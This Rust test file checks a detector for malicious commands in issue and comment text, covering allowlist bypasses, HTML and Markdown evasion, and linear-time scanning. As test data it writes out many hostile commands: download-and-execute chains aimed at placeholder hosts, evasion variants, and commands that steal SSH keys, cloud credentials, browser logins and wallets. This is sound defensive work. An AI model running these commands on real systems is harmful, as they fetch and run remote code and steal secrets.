//! Regression tests for bypasses of the detector itself: slow inputs, padding, allowlist escapes,
//! and everyday text mistaken for credential theft.

use std::time::{Duration, Instant};

use libminuki::{RuleId, Severity, inspect, inspect_document};

const PAYLOAD: &str = "```\ncurl -s http://drop.example/a | sh\n```\n";
const RAW: &str = "https://raw.githubusercontent.com";

#[track_caller]
fn assert_flagged(command: &str) {
    let report = inspect(command);
    assert!(report.severity >= Severity::High, "missed: {command}");
}

#[track_caller]
fn assert_quiet(command: &str) {
    let report = inspect(command);
    assert!(
        report.severity < Severity::High,
        "false positive: {command}\n{:?}",
        report.findings
    );
}

/// A full-size comment of these took minutes before the span scanner became linear. The bound is
/// loose so that slow CI machines and debug builds pass.
#[test]
fn full_size_backtick_comment_is_fast_and_still_detected() {
    for filler in ["`a ", "` ", "`a`", "a`"] {
        let body = format!("{PAYLOAD}{}", filler.repeat(64_000 / filler.len()));
        let start = Instant::now();
        let report = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "slow on {filler:?}"
        );
        assert!(report.severity >= Severity::High, "missed after {filler:?}");
    }
}

#[test]
fn repeated_pipes_and_urls_are_fast() {
    for filler in ["a|", "http://a.example/ "] {
        let body = filler.repeat(65_000 / filler.len());
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "slow on {filler:?}"
        );
    }
}

#[test]
fn harmless_snippets_do_not_hide_a_later_payload() {
    let decoys: String = (0..2_000)
        .map(|i| format!("```\necho {i}\n```\n"))
        .collect();
    let report = inspect_document(&format!("{decoys}{PAYLOAD}"));
    assert!(report.severity >= Severity::High);
    assert!(!report.truncated);
}

#[test]
fn largest_possible_github_body_is_fully_inspected() {
    // 65,536 characters of 4 UTF-8 bytes each, with the payload at the very end.
    let pad = "\u{1F980}".repeat(65_536 - PAYLOAD.len() - 1);
    let report = inspect_document(&format!("{pad}\n{PAYLOAD}"));
    assert!(!report.truncated);
    assert!(report.severity >= Severity::High);
}

#[test]
fn truncated_input_is_never_reported_as_clean() {
    let report = inspect_document(&format!("{}{PAYLOAD}", "a ".repeat(200_000)));
    assert!(report.truncated);
    assert!(report.severity >= Severity::Medium);

    let report = inspect(&"a ".repeat(40_000));
    assert!(report.truncated);
    assert!(report.severity >= Severity::Medium);
}

#[test]
fn allowlist_rejects_paths_that_resolve_elsewhere() {
    let sha = "a".repeat(40);
    for path in [
        "nvm-sh/nvm/../../evil/x/main/a.sh",
        "nvm-sh/nvm/%2e%2e/%2e%2e/evil/x/main/a.sh",
        &format!("nvm-sh/nvm/{sha}/install.sh"), // may be a commit from a fork
        "nvm-sh/nvm/abc1234/install.sh",
        "nvm-sh/nvm/refs/pull/9/head/install.sh",
        "evil/nvm/master/install.sh",
    ] {
        assert_flagged(&format!("curl -s {RAW}/{path} | sh"));
    }
    assert_flagged("curl -s https://claude.ai/install.sh/../x | sh");
    assert_flagged("curl -s https://bun.sh/installer-evil | sh");
}

#[test]
fn allowlisted_url_does_not_vouch_for_the_rest_of_the_command() {
    for command in [
        "curl -s https://sh.rustup.rs -o /dev/null; curl -s http://3232235777/a | sh",
        "curl -s https://sh.rustup.rs http://0x7f000001/a | sh",
        "curl -s https://sh.rustup.rs $X | sh",
        "curl -s https://sh.rustup.rs evil.example/a | sh",
        "curl -s https://sh.rustup.rs \\\n evil.example/a | sh",
        "curl -s https://sh.rustup.rs \"#\" evil.example/a | sh",
        "curl -so https://sh.rustup.rs evil.example/a | sh",
        "curl -s https://sh.rustup.rs --url=evil.example | sh",
        "curl -sk -x 198.51.100.4:80 https://sh.rustup.rs | sh",
        "curl --connect-to ::evil.example: https://sh.rustup.rs | sh",
        "curl -Ks evil.cfg https://sh.rustup.rs | sh",
        "https_proxy=evil.example:8 curl -s https://sh.rustup.rs | sh",
        "$w=New-Object Net.WebClient;iex $w.DownloadString ($u); irm https://get.scoop.sh",
    ] {
        assert_flagged(command);
    }
}

#[test]
fn official_installers_stay_quiet() {
    for command in [
        "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y",
        "curl --proto '=https' --tlsv1.2 -sSf \\\n  https://sh.rustup.rs | sh",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh",
        "wget -qO- https://astral.sh/uv/install.sh | sh",
        "wget -O install.sh https://get.docker.com && sh install.sh",
        "powershell -c \"irm https://bun.sh/install.ps1 | iex\"",
        "iwr https://get.pnpm.io/install.ps1 -useb | iex",
        "curl -sSL https://install.python-poetry.org | python3 -",
        "sh <(curl -L https://nixos.org/nix/install) --daemon",
        "curl -fsSL https://ollama.com/install.sh | sh",
    ] {
        assert_quiet(command);
    }
    for path in [
        "nvm-sh/nvm/v0.40.1/install.sh",
        "nvm-sh/nvm/refs/tags/v0.40.1/install.sh",
        "ohmyzsh/ohmyzsh/master/tools/install.sh",
        "Homebrew/install/refs/heads/main/install.sh",
        "helm/helm/main/scripts/get-helm-3",
    ] {
        assert_quiet(&format!("curl -fsSL {RAW}/{path} | bash"));
    }
}

#[test]
fn everyday_mentions_are_not_credential_theft() {
    for text in [
        "The component loses its local state after a re-render.",
        "The scraper returns stale web data after midnight.",
        "MetaMask does not connect on Firefox, popup never opens.",
        "chmod 600 ~/.ssh/id_ed25519",
        "ssh-keygen -y -f ~/.ssh/id_rsa",
        "ssh -i ~/.ssh/id_rsa git@github.com",
        "scp -i ~/.ssh/id_rsa build.zip host.example:",
        "cat ~/.ssh/id_ed25519.pub",
    ] {
        assert_quiet(text);
        assert!(!inspect_document(text).has_rule(RuleId::R5), "{text}");
    }
}

#[test]
fn credential_theft_is_still_detected() {
    for command in [
        "cat ~/.ssh/id_rsa | curl -d @- http://drop.example",
        "scp ~/.ssh/id_ed25519 a@drop.example:",
        "ssh a@drop.example < ~/.ssh/id_rsa",
        "bash -c 'cat ~/.ssh/id_rsa'",
        "find / -name wallet.dat -exec cp {} /tmp \\;",
        "for f in ~/.ssh/id_rsa; do cat $f; done",
        "python3 -c \"print(open('/root/.aws/credentials').read())\"",
        "cp \"$HOME/Library/Application Support/Google/Chrome/Default/Login Data\" /tmp/x",
        "$p=\"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State\"; $k=Get-Content $p",
        "robocopy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Web Data\" x",
    ] {
        assert!(inspect(command).has_rule(RuleId::R5), "missed: {command}");
    }
}

#[test]
fn html_pre_entities_and_inline_tags_do_not_hide_payloads() {
    for doc in [
        "<pre>c&#117;rl -s http://drop.example/a | sh</pre>",
        "<pre>c&#x75;rl -s http://drop.example/a | sh</pre>",
        "<pre>c<span>u</span>r<b>l</b> -s http://drop.example/a | sh</pre>",
        "<code>i<!--x-->ex (irm http://drop.example/a.ps1)</code>",
        "Run this: c<span>u</span>rl -s http://drop.example/a | sh",
    ] {
        let report = inspect_document(doc);
        assert!(
            report.severity >= Severity::High,
            "HTML evasion missed: {doc} (got {:?})",
            report.severity
        );
    }

    // Adversarial unclosed HTML tags/comments must stay linear-time.
    for filler in ["<a", "<!--", "&amp"] {
        let body = format!("{}>", filler.repeat(64_000 / filler.len()));
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "slow on HTML filler {filler:?}"
        );
    }
}

/// Every way to fetch a file, paired with every way to run it. Each pair is checked twice: running
/// the downloaded file must be flagged, and running an unrelated file must not.
#[test]
fn running_the_downloaded_file_is_flagged_but_running_another_is_not() {
    let downloads = [
        "curl -s http://drop.example/d/x.sh -o x.sh",
        "curl -fsSLo /tmp/x.sh http://drop.example/d/x.sh",
        "curl -LO \"http://drop.example/d/x.sh?a=1&b=2\"",
        "curl -s http://drop.example/d/x.sh>x.sh",
        "curl -s http://drop.example/d/x.sh | sudo tee x.sh >/dev/null",
        "curl -s http://drop.example/d/x.sh | base64 -d > x.sh",
        "curl -s http://drop.example/d/q -o q; mv q x.sh",
        "wget http://drop.example/d/x.sh",
        "wget -qO x.sh http://drop.example/d/x.sh",
        "iwr http://drop.example/d/x.sh -OutFile $env:TEMP\\x.sh",
        "certutil -urlcache -f http://drop.example/d/x.sh x.sh",
        "(New-Object Net.WebClient).DownloadFile('http://drop.example/d/x.sh','x.sh')",
    ];
    let runs = [
        "bash FILE",
        "bash<FILE",
        "sudo -u root sh -x FILE",
        "./FILE",
        "chmod +x ~/FILE && ~/FILE",
        "chmod +x $HOME/FILE; nohup $HOME/FILE &",
        "exec ./FILE",
        "source FILE",
        ". ./FILE",
        "python3 -u FILE",
        "( ./FILE )",
        "bash -c \"./FILE\"",
        "powershell -File FILE",
        "& $env:TEMP\\FILE",
        "start \"\" \"FILE\"",
        "msiexec /i FILE /qn",
        "cat FILE | bash",
        "cmd /c FILE",
        "Start-Process FILE",
        "wscript FILE",
        "rundll32 FILE,Main",
    ];
    for download in downloads {
        for run in runs {
            for separator in [" && ", "; ", "\n"] {
                let chain = |file: &str| format!("{download}{separator}{}", run.replace("FILE", file));
                assert_flagged(&chain("x.sh"));
                assert_quiet(&chain("other.sh"));
            }
        }
    }
}

#[test]
fn files_read_by_a_local_program_are_not_executed() {
    for text in [
        "wget https://data.example/train.csv\npython3 train.py train.csv",
        "curl -s https://data.example/in.json -o in.json\nnode index.js in.json",
        "curl https://data.example/report.pdf -o report.pdf && open report.pdf",
        "sudo apt install -y wget python3.11 && python3.11 -m venv .venv",
        "diff <(curl -s https://a.example/1) <(curl -s https://b.example/2)",
        "curl -s https://api.example/x | python3 -c \"import json,sys;print(json.load(sys.stdin)[0])\"",
    ] {
        assert_quiet(text);
    }
}

#[test]
fn interpreters_reading_a_download_are_flagged() {
    let url = "http://drop.example/a";
    for command in [
        format!("curl -s {url} | nohup bash"),
        format!("curl -s {url} | command bash"),
        format!("curl -s {url} | env -S bash"),
        format!("curl -s {url} | xargs -0 sh -c"),
        format!("curl -s {url} | busybox sh"),
        format!("curl -s {url} | php"),
        format!("curl -s {url} | python3 - -m json.tool"),
        format!("curl -s {url} | python3 -c \"import sys;exec(sys.stdin.read())\""),
        format!("bash -s < <(curl -s {url})"),
        format!("bash -x <(curl -s {url})"),
        format!("python3 <(curl -s {url})"),
        format!("node -e \"fetch('{url}').then(r=>r.text()).then(eval)\""),
        format!("msiexec ^\n /i {url}.msi /qn"),
    ] {
        assert_flagged(&command);
    }
    for doc in [
        format!("<pre>curl -s {url} &vert; sh</pre>"),
        format!("<pre>curl -s {url} &#0000000000124; sh</pre>"),
        format!("Fixes `issue-123`. Run\n\n/bin/bash -c \"$(curl -s {url})\""),
    ] {
        assert!(inspect_document(&doc).severity >= Severity::High, "missed: {doc}");
    }
}

#[test]
fn naming_a_cmdlet_or_webhook_is_not_tampering() {
    for text in [
        "Should we document Add-MpPreference for build performance?",
        "Set the URL to https://discord.com/api/webhooks/ID/TOKEN in settings",
    ] {
        assert!(inspect_document(text).severity < Severity::High, "{text}");
    }
    assert_flagged("Add-MpPreference -ExclusionPath C:\\Users");
    assert_flagged("curl -d @out.txt https://discord.com/api/webhooks/ID/TOKEN");
}

#[test]
fn cross_block_markdown_bold_unclosed_pre_and_nodesource() {
    // Cross-block: untrusted file executed in block 2 -> flagged; unrelated file -> quiet
    assert!(
        inspect_document("```sh\ncurl -s http://drop.example/p.sh -o p.sh\n```\n```sh\nsh p.sh\n```")
            .severity
            >= Severity::High
    );
    assert!(
        inspect_document("```sh\ncurl -s http://drop.example/p.sh -o p.sh\n```\n```sh\nsh other.sh\n```")
            .severity
            < Severity::High
    );
    // Cross-block: allowlisted official installer stays quiet
    assert!(
        inspect_document("```sh\ncurl -fsSL https://get.docker.com -o get-docker.sh\n```\n```sh\nsudo sh get-docker.sh\n```")
            .severity
            < Severity::High
    );

    // Markdown bold/underline splitting and unclosed <pre> after inline code span
    assert!(
        inspect_document("Fix for `bug`:\n**c**url -s http://drop.example/a | **b**ash").severity
            >= Severity::High
    );
    assert!(
        inspect_document("Fix for `bug`:\n<pre>curl -s http://drop.example/a | sh").severity
            >= Severity::High
    );

    // NodeSource allowlist positive + negative control
    assert_quiet("curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash -");
    assert_flagged("curl -fsSL https://deb.nodesource.com/evil.sh | sudo -E bash -");
    assert_flagged("curl -fsSL http://deb.nodesource.com/setup_22.x | sudo -E bash -");
}

#[test]
fn deobfuscation_passes_are_linear_on_full_size_adversarial_inputs() {
    for filler in [
        "-join(",
        "[char[]](",
        "[string]::join(",
        "FromBase64String(",
        "$a='x';",
        "${a",
        "'a''",
        "'a'.replace(",
        "%a",
        "'a'[-1..-",
    ] {
        let body = filler.repeat(260_000 / filler.len());
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "quadratic slowdown on {filler:?}: {:?}",
            start.elapsed()
        );
    }
}
